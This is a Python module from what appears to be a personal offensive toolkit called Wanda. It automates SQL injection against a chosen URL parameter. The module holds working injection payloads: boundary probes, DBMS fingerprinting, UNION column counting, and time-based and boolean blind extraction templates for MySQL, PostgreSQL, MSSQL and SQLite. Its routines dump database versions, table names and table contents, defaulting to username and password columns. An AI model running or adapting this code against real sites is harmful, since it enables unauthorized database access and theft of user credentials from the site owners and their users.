# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_sqli_dump.py — REPLACE. Full blind/time/boolean/union SQLi dump.
import urllib.parse
import re
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_sqli_dump",
    "category": "web",
    "description": "SQLi dump — UNION + blind boolean + time-based. Works without UNION.",
    "short_desc": "SQLi auto-dump (blind+union)",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "PARAM": "",
    "DBMS": "auto",
    "MODE": "auto",          # auto | union | blind | time
    "DUMP": "all",           # version | db | tables | columns | data | all
    "TABLE": "",
    "COLUMNS": "",
    "LIMIT": "5",
    "DELAY": "0.1",
    "THREADS": "5",
    "TIMEOUT": "10",
    "TRUE_STRING": "",
    "FALSE_STRING": "",
    "BLIND_START": 1,
}
REQUIRED = ["TARGET", "PARAM"]

BOUNDARIES = [
    ("'", "-- -"),
    ("'", "#"),
    ('"', "-- -"),
    (")", "-- -"),
    ("'))", "-- -"),
    ("'", ""),
]

TIME_DBMS = {
    "mysql": "IF(ASCII(SUBSTRING(({query}),{pos},1))>{mid},SLEEP({t}),0)",
    "postgres": "CASE WHEN ASCII(SUBSTRING(({query}),{pos},1))>{mid} THEN pg_sleep({t}) ELSE 0 END",
    "mssql": "IF ASCII(SUBSTRING(({query}),{pos},1))>{mid} WAITFOR DELAY '0:0:{t}'",
}

BOOL_DBMS = {
    "mysql": "AND ASCII(SUBSTRING(({query}),{pos},1))>{mid}",
    "postgres": "AND ASCII(SUBSTRING(({query}),{pos},1))>{mid}",
    "mssql": "AND ASCII(SUBSTRING(({query}),{pos},1))>{mid}",
    "sqlite": "AND UNICODE(SUBSTR(({query}),{pos},1))>{mid}",
}


def _send(client, url, param, value, timeout=10):
    parsed = urllib.parse.urlparse(url)
    qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
    qs[param] = value
    if parsed.query:
        new_url = urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(qs)))
        return client.get(new_url, timeout=timeout)
    return client.post(url, data=urllib.parse.urlencode(qs).encode(), timeout=timeout)


def _auto_boundary(client, url, param):
    base_r = _send(client, url, param, "1")
    base_body = base_r.body or ""
    base_len = len(base_body)
    base_status = base_r.status

    best = ("'", "-- -")
    for prefix, suffix in BOUNDARIES:
        payload = prefix + "1" + (" " + suffix if suffix else "")
        r = _send(client, url, param, payload)
        if not r.ok:
            continue
        body_low = (r.body or "").lower()
        if any(w in body_low for w in ("sql syntax", "mysql", "postgresql", "sqlite", "unclosed")):
            return prefix, suffix, r
        if r.status != base_status or abs(len(r.body) - base_len) > 50:
            best = (prefix, suffix)
            if r.status != base_status:
                return prefix, suffix, r
    return best[0], best[1], base_r


def _detect_dbms(client, url, param, prefix, suffix):
    r = _send(client, url, param, prefix + "1' AND 1=CAST('a' AS int)-- " + suffix)
    body = (r.body or "").lower() if r.ok else ""
    if "mysql" in body or "mariadb" in body: return "mysql"
    if "postgres" in body or "pg_" in body: return "postgres"
    if "mssql" in body or "sql server" in body: return "mssql"
    if "sqlite" in body: return "sqlite"
    return "mysql"


def _time_test(client, url, param, payload, timeout):
    start = time.time()
    try:
        _send(client, url, param, payload, timeout=timeout)
    except Exception:
        pass
    return time.time() - start


def _blind_extract_char_bool(client, url, param, prefix, suffix, query, pos, dbms, timeout):
    lo, hi = 32, 126
    template = BOOL_DBMS.get(dbms, BOOL_DBMS["mysql"])
    base_r = _send(client, url, param, prefix + "1" + suffix, timeout=timeout)
    base_len = len(base_r.body or "") if base_r.ok else 0
    while lo <= hi:
        mid = (lo + hi) // 2
        payload = prefix + template.format(query=query, pos=pos, mid=mid) + suffix
        r = _send(client, url, param, payload, timeout=timeout)
        if r.ok:
            current_len = len(r.body or "")
            if abs(current_len - base_len) > 100:
                lo = mid + 1
            else:
                hi = mid - 1
        else:
            hi = mid - 1
    return lo


def _blind_extract_char_time(client, url, param, prefix, suffix, query, pos, dbms, timeout, t=3):
    template = TIME_DBMS.get(dbms, TIME_DBMS["mysql"])
    lo, hi = 32, 126
    while lo <= hi:
        mid = (lo + hi) // 2
        payload = prefix + template.format(query=query, pos=pos, mid=mid, t=t) + suffix
        elapsed = _time_test(client, url, param, payload, timeout + t + 2)
        if elapsed >= t * 0.7:
            lo = mid + 1
        else:
            hi = mid - 1
    return lo


def _blind_extract_string(client, url, param, prefix, suffix, query, dbms, max_len=64, timeout=10, mode="time"):
    chars = []
    for pos in range(1, max_len + 1):
        if mode == "time":
            ch = _blind_extract_char_time(client, url, param, prefix, suffix, query, pos, dbms, timeout)
        else:
            ch = _blind_extract_char_bool(client, url, param, prefix, suffix, query, pos, dbms, timeout)
        if ch < 32 or ch > 126:
            break
        chars.append(chr(ch))
        print(f"{C.DIM}    [{pos}]: {''.join(chars)}{C.RESET}", end="\r")
    return "".join(chars)


def _union_try(client, url, param, prefix, suffix, dbms):
    for n in range(1, 20):
        payload = prefix + f" ORDER BY {n}" + suffix
        r = _send(client, url, param, payload)
        if not r.ok:
            break
        if "error" in (r.body or "").lower() or "syntax" in (r.body or "").lower():
            return n - 1
    return None


def _extract_union(client, url, param, prefix, suffix, cols, query, dbms):
    col_template = ",".join([f"({query})"] + ["NULL"] * (cols - 1))
    payload = prefix + " UNION SELECT " + col_template + suffix
    r = _send(client, url, param, payload)
    if not r.ok:
        return None
    return r.body


def run(options, findings=None):
    target = options["TARGET"].strip()
    param = options["PARAM"].strip()
    mode_opt = options.get("MODE", "auto").lower()
    dump = options.get("DUMP", "all").lower()
    dbms_opt = options.get("DBMS", "auto").lower()
    table_opt = options.get("TABLE", "").strip()
    columns_opt = [c.strip() for c in options.get("COLUMNS", "").split(",") if c.strip()]
    timeout = int(options.get("TIMEOUT", "10"))

    client = get_client(findings.workspace if findings else "default")
    module("SQLi DUMP (UNION + BLIND + TIME)")
    info(f"Target: {target}")
    info(f"Param: {param}")

    prefix, suffix, sample_resp = _auto_boundary(client, target, param)
    found(f"boundary: prefix={prefix!r} suffix={suffix!r}")
    if not sample_resp.ok:
        warn("target may not be reachable")

    dbms = dbms_opt
    if dbms == "auto":
        dbms = _detect_dbms(client, target, param, prefix, suffix)
        info(f"DBMS: {dbms}")
    else:
        info(f"DBMS: {dbms}")

    divider()
    mode = mode_opt
    cols = None
    if mode == "auto":
        cols = _union_try(client, target, param, prefix, suffix, dbms)
        if cols:
            info(f"UNION works — {cols} columns detected")
            mode = "union"
        else:
            info("UNION failed — switching to blind/time extraction")
            test_payload = prefix + TIME_DBMS.get(dbms, TIME_DBMS["mysql"]).format(
                query="SELECT 1", pos=1, mid=50, t=3
            ) + suffix
            elapsed = _time_test(client, target, param, test_payload, timeout + 5)
            if elapsed >= 2.0:
                info(f"time-based injection works ({elapsed:.1f}s delay)")
                mode = "time"
            else:
                info("time-based didn't trigger — trying boolean")
                mode = "blind"
    info(f"extraction mode: {mode}")

    divider()
    if dump in ("version", "all"):
        q = "SELECT VERSION()" if dbms == "mysql" else "SELECT version()"
        if mode == "union" and cols:
            body = _extract_union(client, target, param, prefix, suffix, cols, q, dbms)
            if body:
                m = re.search(r"(\d+\.\d+\.\d+[^\s<]*)", body)
                if m:
                    found(f"DBMS version: {m.group(1)}")
                    if findings:
                        findings.add_vuln({"type": "sqli_version", "url": target, "param": param,
                                           "detail": m.group(1)}, severity="HIGH")
        else:
            info("extracting version (blind)...")
            ver = _blind_extract_string(client, target, param, prefix, suffix, q,
                                         dbms, max_len=30, timeout=timeout, mode=mode)
            if ver:
                found(f"DBMS version: {ver}")
                if findings:
                    findings.add_vuln({"type": "sqli_version", "url": target, "param": param,
                                       "detail": ver}, severity="HIGH")

    if dump in ("db", "all"):
        q = "SELECT DATABASE()"
        if mode == "union" and cols:
            body = _extract_union(client, target, param, prefix, suffix, cols, q, dbms)
            if body:
                info(f"database: {body[:100]}")
        else:
            info("extracting database name (blind)...")
            db_name = _blind_extract_string(client, target, param, prefix, suffix, q,
                                             dbms, max_len=30, timeout=timeout, mode=mode)
            if db_name:
                found(f"database: {db_name}")
                if findings:
                    findings.add_vuln({"type": "sqli_database", "url": target, "param": param,
                                       "detail": db_name}, severity="HIGH")

    if dump in ("tables", "all"):
        tables_query = "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=DATABASE()"
        if mode == "union" and cols:
            body = _extract_union(client, target, param, prefix, suffix, cols, tables_query, dbms)
            if body:
                info(f"tables response: {body[:200]}")
        else:
            info("extracting tables (blind)...")
            tables_str = _blind_extract_string(client, target, param, prefix, suffix,
                                                tables_query, dbms, max_len=200,
                                                timeout=timeout, mode=mode)
            if tables_str:
                found(f"tables: {tables_str[:200]}")
                if findings:
                    findings.add_vuln({"type": "sqli_tables", "url": target, "param": param,
                                       "detail": tables_str[:200]}, severity="CRITICAL")

    if dump in ("data", "all") and table_opt:
        info(f"extracting data from {table_opt}...")
        cols_to_dump = columns_opt or ["username", "password"]
        for col in cols_to_dump:
            query = f"SELECT GROUP_CONCAT({col}) FROM {table_opt}"
            if mode == "union" and cols:
                body = _extract_union(client, target, param, prefix, suffix, cols, query, dbms)
                if body:
                    info(f"{table_opt}.{col}: {body[:200]}")
            else:
                data = _blind_extract_string(client, target, param, prefix, suffix, query,
                                              dbms, max_len=200, timeout=timeout, mode=mode)
                if data:
                    found(f"{table_opt}.{col}: {data[:200]}")
                    if findings:
                        findings.add_vuln({"type": "sqli_data", "url": target, "param": param,
                                           "detail": f"{table_opt}.{col}: {data[:200]}"},
                                          severity="CRITICAL")

    divider()
    success("SQLi dump complete")
